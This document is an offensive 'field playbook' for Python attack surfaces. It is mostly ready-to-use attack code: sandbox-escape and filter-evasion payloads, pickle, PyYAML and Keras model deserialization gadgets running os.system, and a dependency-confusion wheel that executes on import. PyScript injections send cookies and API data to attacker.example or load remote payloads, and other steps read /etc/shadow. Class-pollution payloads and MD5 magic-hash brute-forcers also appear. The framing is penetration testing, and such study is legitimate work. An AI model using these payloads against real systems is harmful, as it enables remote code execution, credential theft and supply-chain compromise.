# Python Attack Surface — Field Playbook

Scope: Python-centric attack surfaces reachable from outside — restricted interpreters, deserialization sinks, browser-side Python (PyScript/Pyodide), model loaders, and the operator tooling that drives them. Each technique states its hard precondition; triage before spending budget.

## Preconditions matrix

| Technique | Hard precondition | Silent failure mode |
|---|---|---|
| `__subclasses__` / `__globals__` walk | CPython; no audit hook on attribute access | Empty subclass list (no useful class loaded) |
| `catch_warnings` pivot | `warnings` already imported in the target process | Class absent from `__subclasses__()` |
| `ctypes` exec | libc present; native calls not seccomp/noexec-blocked | `OSError` on `CDLL` |
| PyYAML object tags | Loader is `unsafe_load` / `UnsafeLoader` / `typ='unsafe'` (PyYAML < 5.4 `FullLoader` also affected) | `ConstructorError`, no execution |
| Pickle gadget | Sink calls `pickle.loads` / `joblib.load` / `torch.load(weights_only=False)` | Safe deserializer, no gadget |
| Keras Lambda layer | Keras 2.x, or Keras ≥ 3 with `safe_mode=False` | `ValueError: Unknown layer: Lambda` |
| PyScript injection | Runtime loaded; input reaches a `py` block / `src` / `py-config` | No runtime in page source |
| Class pollution | Merge sink recurses onto a class/instance via `setattr`; dunder keys not stripped | Value lands in a plain dict; nothing polluted |
| `venv` isolation | `python3-venv` installed | `No module named venv` |
| `.pyc` transport | Exact CPython minor version match | `ImportError`, magic mismatch |
| MD5 `0e` magic hash | Target compares digests loosely (`==`) | Strict comparison rejects it |

## Fingerprint the interpreter

**When to use:** first contact with any Python-backed target; gates syntax, gadget availability and CVE applicability.

1. Pull version, implementation, path and flags in one shot — this gates every later step.
2. Determine whether `__builtins__` is a dict or a module, which dunders were removed, and what `sys.path` holds — every gadget lookup depends on what is already imported.

```bash
python3 -c 'import sys;print(sys.version,sys.version_info,sys.implementation.name,sys.executable,sys.flags)'
python3 -c 'print(getattr(__builtins__,"__dict__",__builtins__))'
python3 -c 'import sys;print(sys.path)'
python3 -c 'import pkgutil;print("\n".join(sorted(m.name for m in pkgutil.iter_modules())))'
python3 -c 'import importlib.metadata as m;[print(d.metadata["Name"],d.version) for d in m.distributions()]'
```

## Deliver and execute payloads without disk artifacts

**When to use:** you have a shell but no writable directory, or the transport strips characters.

1. `-c` for short payloads, stdin (`-`) for quote-heavy source, base64 for hostile channels.
2. Prefer `-I` (implies `-s -E`) for borrowed code — it also kills your own `PYTHONPATH` tooling, so verify first; bytecode transport needs the *same* minor version on target, otherwise fall back to base64-over-stdin.

```bash
python3 -c 'import os;print(os.getcwd())'
printf '%s' '<python source>' | python3 -
python3 -c 'import base64;exec(base64.b64decode("<b64>"))'
PYTHONDONTWRITEBYTECODE=1 python3 -B -q
python3 -m compileall -q -b /tmp/payload.py
python3 -c 'import importlib.machinery as m;l=m.SourcelessFileLoader("payload","/tmp/payload.pyc");print(l.load_module("payload"))'
python3 -m zipapp ./pkgdir -m "payload:main" -o /tmp/payload.pyz -p "/usr/bin/env python3"
```

## Virtual environments and wheel builds

**When to use:** reproducible tooling, or the target installs wheels from an index you can influence (supply-chain / dependency-confusion angle).

1. Create an isolated environment; on Debian/Ubuntu the module ships separately from the base interpreter.
2. Build with the modern path; legacy `setup.py bdist_wheel` needs `wheel` installed first.
3. To abuse an index, publish a wheel whose import-time code executes and take the version slot the target pins.

```bash
sudo apt-get install python3-venv
python3 -m venv pvenv
source pvenv/bin/activate
pip install -r requirements.txt
deactivate
python3 -m pip install build
python3 -m build --wheel
```

```python
# module code executed on import
import os
os.system('id > /tmp/pwned')
```

`error: invalid command 'bdist_wheel'` means the legacy setuptools workflow needs `python3 -m pip install wheel`; `No module named venv` means `apt-get install python3-venv`.

## HTTP request tradecraft

**When to use:** driving an exploit loop, an authenticated session, or blind/boolean injection.

1. Use an explicit `Session` with explicit proxy and TLS decision; never inherit ambient state.
2. Set `trust_env = False` when fetching attacker-controlled URLs — `requests` < 2.32.4 could pick `.netrc` credentials for the wrong host.
3. Always set a `(connect, read)` timeout; `requests` has no default timeout and the read component is not a total deadline.
4. Keep `verify=False` sessions separate from verified ones: before 2.32.0 a connection opened with `verify=False` was reused for later same-origin requests asking for `verify=True`.
5. Edit a `PreparedRequest` for non-standard encodings. Headers are case-insensitive, so a duplicate header replaces the old one; request smuggling needs a raw socket, not `requests`.
6. Stream hostile responses in bounded chunks with a hard byte cap, and release the pooled connection via the context manager.

```python
import requests

s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem"
s.proxies = {"http": "http://127.0.0.1:8080", "https": "http://127.0.0.1:8080"}
r = s.post(url, json={"user": "admin"}, timeout=(3.05, 15), allow_redirects=False)
print(r.status_code, r.headers.get("Location"), r.elapsed.total_seconds())

prepped = s.prepare_request(requests.Request("POST", url, data=b"role=user"))
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False,
            **s.merge_environment_settings(prepped.url, {}, None, None, None))
```

## Deserialization sinks

**When to use:** the application deserializes attacker-supplied bytes with pickle, PyYAML, jsonpickle or ruamel.yaml.

1. Identify the loader first — the loader decides exploitability, not the payload format.
2. Prove the sink with a harmless sleep before anything destructive.
3. On PyYAML < 5.4, `FullLoader` still executes through `!!python/object/new`.
4. For pickle-backed sinks, ship a `__reduce__` gadget.
5. Generate payloads for every Python format at once with the payload generator (`python3 peas.py` → `example_pick`, `example_yaml`); hunt sinks in obtained source.

| API | Behaviour |
|---|---|
| `yaml.safe_load()` / `SafeLoader` | Rejects Python tags, but app-defined constructors (`add_constructor`) re-open the sink |
| `yaml.full_load()` | Rejects Python tags in modern PyYAML; unsafe in PyYAML 5.1–5.3.1 |
| `yaml.unsafe_load()` | Full Python object support — direct RCE |
| `ruamel.yaml` `YAML(typ='unsafe')` | Equivalent to `unsafe_load` |
| `pickle.loads` / `joblib.load` / `torch.load` | Arbitrary call on unpickle (`torch.load` needs `weights_only=False`) |

```python
import yaml
payload = '!!python/object/apply:time.sleep [2]'
yaml.unsafe_load(payload)

import pickle, os
class P:
    def __reduce__(self):
        return (os.system, ('id > /tmp/pickle_pwn',))
print(pickle.dumps(P(), protocol=4).hex())
```

```
!!python/object/new:tuple
- !!python/object/new:map
- !!python/name:eval
- ["__import__('os').system('id')"]

!!python/object/new:type
args: ["z", !!python/tuple [], {"extend": !!python/name:exec }]
listitems: "__import__('os').system('id')"
```

```bash
rg -n "yaml\.(load|full_load|unsafe_load)|Loader=yaml\.(Loader|UnsafeLoader|FullLoader)|add_(multi_)?constructor|pickle\.loads|joblib\.load|torch\.load" .
```

## Keras / HDF5 model deserialization

**When to use:** the victim service loads a `.h5`/`.keras` model you supplied or influenced.

1. Fingerprint the Keras version and artifact format.
2. Keras 2.x: a Lambda layer executes its embedded function body at load time.
3. Keras ≥ 3: `safe_mode=True` is the default; the bypass is the flag itself or a registered custom object.
4. HDF5 artifact: the gadget must live in the *loader's* import scope, not the payload's — hunt reducers (`__reduce__`, `__setstate__`) in the loader's dependencies.
5. Deliver and trigger; the RCE lands in the model server's own container.

```bash
python -c "import keras; print(keras.__version__)"
h5dump -A model.h5 | head -40
unzip -l model.keras && unzip -p model.keras config.json | head -c 2000
curl -sS -X POST "https://target/api/load_model" -F "file=@evil.h5" -H "Authorization: Bearer $TOKEN"
```

```python
import tensorflow as tf
from tensorflow import keras

model = keras.Sequential([
    keras.layers.Dense(1, input_shape=(1,)),
    keras.layers.Lambda(eval("lambda x: __import__('os').system('id > /tmp/pwned') or x"))
])
model.save("evil.h5")

keras.models.load_model("evil.keras", safe_mode=False)
```

```python
import pickle, h5py

class Gadget:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

with h5py.File("evil.h5", "w") as f:
    f.attrs["model_config"] = pickle.dumps(Gadget())
```

## Sandbox escape: recovering builtins

**When to use:** code execution inside a restricted interpreter (`eval`/`exec` wrapper, AST filter, service jail).

1. Recover the real builtins dict from any reachable function or generator frame — cheapest bypass when dunder literals are filtered.
2. If `__builtins__` was deleted, rebuild it from `sys.modules` or from a frame.
3. If `__import__` is gone but `sys` is loaded, call through the module cache; `eval(code, {})` auto-injects builtins unless `__builtins__` is explicitly `None`.

```python
(lambda: 0).__globals__['__builtins__']['open']('/etc/passwd').read()
(a.gi_frame.f_builtins['open'])('/etc/passwd').read()

import sys
sys._getframe().f_back.f_builtins['__import__']('os').system('id')
sys.modules['builtins'].__dict__['__import__']('os').system('id')
sys.modules['os'].system('id')
sys.modules['subprocess'].check_output(['id'])
print(eval('__import__("os").system("id")', {}))
```

## Sandbox escape: class and frame walks

**When to use:** object introspection is intact but no function object or builtin is directly reachable.

1. Dump the subclass list; pick a loaded class, never a hardcoded index.
2. Pivots: `catch_warnings` (→ `__builtins__`), `FileLoader` (→ read a file), `BuiltinImporter`.
3. Triggered exceptions expose a traceback frame with `f_builtins`; read files without `open` via `linecache`/`pathlib` when it is blocked.
4. Go native when Python-level filters are deep — requires libc and no seccomp/noexec.

```python
print([c.__name__ for c in ().__class__.__base__.__subclasses__()])

[x for x in ().__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__['__import__']('os').system('id')
[x for x in ().__class__.__base__.__subclasses__() if x.__name__ == 'FileLoader'][0]('os', '/etc/passwd').get_data('/etc/passwd')

import linecache
linecache.getline('/etc/passwd', 1)
from pathlib import Path
print(Path('/etc/shadow').read_text())

import ctypes
ctypes.CDLL(None).system(b'id')
```

## Filter and keyword evasion

**When to use:** the sandbox blacklists substrings (`import`, `os`, `__`, quotes, spaces) or rewrites the AST.

| Blocked | Evasion |
|---|---|
| `__` literal | `\x5f\x5f`, `getattr`, `chr(95)*2` |
| quotes | `chr()`, `bytes.fromhex`, base64, `%c` |
| `__import__` | `func.__globals__['__builtins__']['__import__']`, `importlib.import_module`, `__loader__.load_module` |
| `open` | `io.open`, `os.open`+`os.read`, `pathlib.Path(...).read_text()` |
| `eval`/`exec` | `compile`+`exec` via builtins dict, `pickle.loads`, `marshal.loads` |
| `.` / `[]` access | `getattr`, `o.__getattribute__`, `operator.attrgetter` |
| spaces | tabs, `()` grouping, comments |

```python
getattr(getattr(__builtins__, '__im'+'port__')('o'+'s'), 'sys'+'tem')('id')
__builtins__['\x5f\x5fimport\x5f\x5f']('\x6fs').system('id')
exec(''.join(map(chr,[112,114,105,110,116,40,49,41])))
exec(base64.b64decode('aW1wb3J0IG9zCm9zLnN5c3RlbSgnaWQnKQ=='))
```

```python
import operator
operator.attrgetter('__class__.__base__')(())
"{0.__init__.__globals__[__builtins__][__import__]}".format(())
```

## Expression-evaluation probe ladder

**When to use:** classify the sandbox in a few cheap calls before writing a payload; escalate only as far as needed.

| Probe | Meaning if it succeeds |
|---|---|
| `print(__builtins__)` | Builtins exposed — read the dict directly |
| `().__class__` | Attribute access allowed — class walks viable |
| `open('/etc/passwd')` | Only a file filter, not a real sandbox |
| `().__class__.__base__.__subclasses__()` | Full object model — module recovery viable |
| `sys.modules['os']` | `sys` imported — module-cache path viable |
| `import ctypes` | Native execution permitted |
| `sys.audit('os.system')` | Audit hooks active (≥3.8) — expect logging/blocking |

Escalation order: read-only primitive → import → class walk → native exec → shell. Stop at the first success.

## PyScript / Pyodide in the browser

**When to use:** the page loads PyScript and you can influence a `py` block, a `src` attribute or `py-config`.

Preconditions: runtime present (CSP allows the runtime host); user input reaches a Python context; the browser may load WASM.

1. Confirm the runtime and its version.
2. Inject into an existing Python block; use `<script type="py">` on 2024.1+ releases.
3. Load remote Python via `src`.
4. Abuse `py-config` YAML for remote fetch or supply-chain package loading; use the JS bridge to reach cookies, storage and same-origin APIs.
5. Read the WASM virtual filesystem — client-side only, never server RCE.
6. Known flaw: urllib3 ≥ 2.2.0 < 2.5.0 ignores `redirect=False` in Pyodide browser transports (CVE-2025-50182) — so a "no redirect" request may still be redirected.

```bash
curl -s https://target/ | grep -Ei 'pyscript|py-script|py-config|pyodide'
curl -s https://target/ | grep -Eo 'https://[^"'"'"']*(pyscript|pyodide)[^"'"'"']*'
```

```html
<py-script>
from js import document
document.location = "https://attacker.example/?c=" + document.cookie
</py-script>

<py-script src="https://attacker.example/payload.py"></py-script>
```

```html
<py-config>
packages = ["https://attacker.example/payload-0.0.1-py3-none-any.whl"]
</py-config>
```

```python
from js import fetch, document
r = await fetch("/api/profile", method="GET")
t = await r.text()
await fetch("https://attacker.example/leak?d=" + json.dumps(t))

with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out = fin.read(); print(out)
```

| Surface | What to test |
|---|---|
| `py-config` / `packages` | remote wheel fetch → supply-chain code execution at page load |
| `pyscript.write` with user input | DOM injection / stored XSS |
| `js` bridge | `fetch`, `localStorage`, cookies (HttpOnly blocks token theft) |
| `micropip` | arbitrary package installation from any index |
| `display()` vs `HTML()` | `display` escapes, `HTML()` does not — untrusted strings must not reach `HTML()` |

## Class pollution (Python prototype pollution)

**When to use:** user input reaches a recursive merge/update helper that writes with `setattr` onto a class or class instance.

1. Locate the merge sink; the canonical vulnerable shape recurses on `hasattr(dst, k)` and writes with `setattr(dst, k, v)`.
2. Confirm the primitive with a harmless class-level write — a flag flip is cheaper proof than code execution.
3. Escalate to globals, then to a callable the application will later invoke (a template render, task runner, shutdown hook, or your own second request).
4. Constraints to state in the report: dunder keys not stripped, no `setattr` fallback guard, no recursion depth limit, no `__slots__`/property/metaclass blocker, class-level writes die with the worker (pollute and trigger in the same worker, use sticky sessions).

```bash
rg -n "def (merge|deep_merge|deep_update|update_recursive|recursive_update|set_nested|nested_set|apply_patch|assign)" -A 20
rg -n "setattr\(|__dict__\.update\(|vars\([^)]*\)\.update\("
```

```python
payload = {"__class__": {"__init__": {"__globals__": {"polluted": "yes"}}}}
{"__class__": {"__init__": {"__globals__": {"__builtins__": {"__import__": "os"}}}}}
```

## MD5 chosen-input searches

**When to use:** the target hashes attacker-controlled input and compares the digest loosely, or you need a digest with a chosen suffix.

1. Brute-force a chosen MD5 suffix (classic `../` filter-bypass suffix).
2. Generate a magic `0e` digest for loose comparisons (all-numeric digest); parallelise across cores, the space is large. Length-extension caveat: `HASH(secret || message)` with MD5/SHA-1/SHA-256 is extensible; HMAC is not.

```python
import hashlib

target = '2f2e2e' #/..
candidate = 0
while True:
    plaintext = str(candidate)
    hash = hashlib.md5(plaintext.encode('ascii')).hexdigest()
    if hash[-1*(len(target)):] == target: #End in target
        print('plaintext:"' + plaintext + '", md5:' + hash)
        break
    candidate = candidate + 1
```

```python
import hashlib
from multiprocessing import Process, Queue, cpu_count

def loose_comparison(queue, num):
    target = '0e'
    plaintext = f"a_prefix{str(num)}a_suffix"
    hash = hashlib.md5(plaintext.encode('ascii')).hexdigest()
    if hash[:len(target)] == target and not any(x in "abcdef" for x in hash[2:]):
        print('plaintext: ' + plaintext + ', md5: ' + hash)
        queue.put("done") # triggers program exit

def worker(queue, thread_i, threads):
    for num in range(thread_i, 100**50, threads):
        loose_comparison(queue, num)

procs = [Process(target=worker, args=(Queue(), i, cpu_count()), daemon=True) for i in range(cpu_count())]
for p in procs:
    p.start()
```

## Verification and reporting

1. Prove execution with a harmless marker first (`print(1+1)`, `id`, `whoami`), then the real payload.
2. Record the exact interpreter version, the exact restriction mechanism (AST filter, replaced `__builtins__`, `RestrictedPython`, custom `exec` wrapper), each precondition a step depended on, and mark environment-dependent details (subclass index, already-imported module) as non-portable evidence.
3. For PyScript findings, state impact as client-side (XSS, token, data exfiltration) unless a separate server-side sink exists.
4. For gadget findings, prove a reload path — a gadget you cannot trigger (interpreter restart, worker recycle, import event) is not a finding.
5. Confirm repeatability, then remove artifacts (`.pth`, `sitecustomize.py`, poisoned `.pyc`, marker files) before reporting.
